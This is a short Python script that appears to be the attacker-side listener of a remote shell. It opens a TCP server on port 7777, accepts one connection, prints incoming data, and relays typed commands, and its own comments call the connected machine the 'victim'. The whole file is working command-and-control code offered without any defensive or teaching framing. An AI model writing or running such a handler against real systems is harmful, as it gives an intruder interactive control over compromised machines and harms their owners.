import socket
import threading

# Server setup
server_ip = socket.gethostbyname(socket.gethostname())
server_port = 7777
HEADER = 1024  # buffer size for recv
FORMAT = 'utf-8'

server_addr = (server_ip, server_port)
server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind(server_addr)
server.listen()

print(f"[LISTENING] Server running on {server_ip}:{server_port}")

client, addr = server.accept()
print(f"[NEW CONNECTION] {addr} connected.")

# Receive data from victim
def receive():
    while True:
        try:
            message = client.recv(HEADER).decode(FORMAT)
            if message:
                print(message)
        except:
            break

# Send commands to victim
def send():
    while True:
        cmd = input("$ ")
        client.send(cmd.encode(FORMAT))
        if cmd == "exit(0)":
        	break
# Run both functions in parallel
def start():
    threading.Thread(target=receive).start()
    threading.Thread(target=send).start()

start()